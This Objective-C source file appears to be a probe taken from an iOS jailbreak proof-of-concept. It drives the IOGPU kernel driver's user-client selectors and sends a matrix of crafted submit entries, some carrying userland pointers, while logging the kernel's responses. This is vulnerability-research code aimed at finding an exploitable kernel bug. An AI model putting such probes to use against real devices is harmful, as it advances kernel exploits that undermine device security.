/* language: Objective-C — ONLY the IOGPU submit chain from jb_poc.m probe496_new / v496 */
#import "runners.h"
#import "logger.h"
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <string.h>
#import <stdlib.h>

static uint32_t rd32(const void *p) { uint32_t v; memcpy(&v, p, 4); return v; }

static int sel_call(io_connect_t uc, unsigned sel,
                    const unsigned long long *si, unsigned nsc,
                    void *st, size_t stsz,
                    unsigned long long *so, unsigned nsout)
{
    uint32_t ns = nsout;
    size_t szs = 0;
    return (int)IOConnectCallMethod(uc, sel, si, nsc, st, stsz, so, &ns, 0, &szs);
}

void run_all(void)
{
    log_start();
    log_write(@"=== GPUSubmit only (v496) ===");
    log_write(@"log: %@", log_path());

    io_service_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                   IOServiceMatching("IOGPU"));
    if (!svc) {
        log_write(@"[-] no IOGPU service");
        return;
    }
    io_connect_t uc = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &uc);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS || !uc) {
        log_write(@"[-] open fail 0x%x", kr);
        return;
    }
    log_write(@"uc=0x%x", uc);

    vm_address_t dpage = 0;
    if (vm_allocate(mach_task_self(), &dpage, 0x4000, 1) != 0) {
        log_write(@"[-] vm_allocate fail");
        IOServiceClose(uc);
        return;
    }
    unsigned char *desc = (unsigned char *)dpage;
    unsigned char obuf[0x10], dout[0x10], rc[0x10];
    memset(desc, 0, 0x408);

    /* sel6 qcreate — struct 0x408, out slot@0 */
    {
        uint32_t nso = 0;
        size_t osz = 0x10;
        memset(obuf, 0, 0x10);
        int k = (int)IOConnectCallMethod(uc, 6, 0, 0, desc, 0x408, 0, &nso, obuf, &osz);
        unsigned qslot = rd32(obuf + 0);
        log_write(@"sel6 kr=%x q=%u", (unsigned)k, qslot);

        /* sel14 vniodesc — scalars {0x1000, 8}, out slot@8 */
        unsigned long long si14[2] = { 0x1000, 8 };
        nso = 0; osz = 0x10; memset(dout, 0, 0x10);
        k = (int)IOConnectCallMethod(uc, 14, si14, 2, 0, 0, 0, &nso, dout, &osz);
        unsigned dslot = rd32(dout + 8);
        log_write(@"sel14 kr=%x h=%x slot=%u", (unsigned)k, rd32(dout), dslot);
        if (k != 0) {
            IOServiceClose(uc);
            return;
        }

        /* sel24 attach — {qslot, dslot} */
        unsigned long long si24[2] = { qslot, dslot };
        k = sel_call(uc, 24, si24, 2, 0, 0, 0, 0);
        log_write(@"sel24 kr=%x", (unsigned)k);

        /* sel12 newres — types 0..3, id at out+0xc */
        unsigned ids[4] = {0};
        for (int t = 0; t <= 3; t++) {
            unsigned long long si12[2] = { 0x1000, (unsigned)t };
            memset(rc, 0xcc, 0x10);
            uint32_t got = 0;
            size_t sz = 0x10;
            k = (int)IOConnectCallMethod(uc, 12, si12, 2, 0, 0, 0, &got, rc, &sz);
            ids[t] = (k == 0) ? rd32(rc + 12) : 0;
            log_write(@"sel12 t=%d kr=%x id=%u  raw %x %x %x %x",
                      t, (unsigned)k, ids[t],
                      rd32(rc), rd32(rc+4), rd32(rc+8), rd32(rc+12));
        }
        if (!ids[0]) {
            log_write(@"[-] no id0");
            IOServiceClose(uc);
            return;
        }
        log_write(@"ids %u %u %u %u", ids[0], ids[1], ids[2], ids[3]);

        /* sel25 submit matrix — same as v496_submit2 */
        struct {
            unsigned a, b, c, att;
            unsigned long long a10, a18;
            const char *tag;
        } tests[] = {
            { 0,       0,       0, 0,       0, 0, "C0" },
            { ids[0],  ids[0],  0, 0,       0, 0, "A1" },
            { ids[0],  ids[0],  0, ids[0],  0, 0, "A2" },
            { ids[0],  ids[0],  ids[0], 0, 0, 0, "A3" },
            { ids[0],  ids[0],  0, 0,       0, 0x10, "A4" },
            { ids[0],  ids[0],  0, 0,       0, (unsigned long long)desc, "A5" },
            { ids[0],  ids[0],  0, 0,       0x10, 0, "A6" },
            { ids[0],  ids[0],  0, 0,       (unsigned long long)desc, 0, "A7" },
            { ids[0],  ids[1],  0, 0,       0, 0, "A8" },
        };

        for (size_t i = 0; i < sizeof(tests) / sizeof(tests[0]); i++) {
            if (i == 8 && !ids[1]) continue;
            unsigned char ents[0x40];
            memset(ents, 0, sizeof ents);
            *(unsigned *)(ents + 0x00) = tests[i].a;
            *(unsigned *)(ents + 0x04) = tests[i].b;
            *(unsigned *)(ents + 0x08) = tests[i].c;
            *(unsigned long long *)(ents + 0x10) = tests[i].a10;
            *(unsigned long long *)(ents + 0x18) = tests[i].a18;
            *(unsigned *)(ents + 0x20) = tests[i].att;

            unsigned long long si[4] = { qslot, 0, 1, 0x40 };
            unsigned long long so[2] = { 0xdeadbeefULL, 0 };
            k = sel_call(uc, 25, si, 4, ents, 0x40, so, 1);
            /* tag is const char* — use %s, not %@ */
            log_write(@"sel25 %s a=%u b=%u c=%u att=%u kr=%x status=%llx",
                      tests[i].tag,
                      tests[i].a, tests[i].b, tests[i].c, tests[i].att,
                      (unsigned)k, so[0]);
        }
    }

    IOServiceClose(uc);
    log_write(@"=== done ===");
    log_write(@"full log: %@", log_path());
}
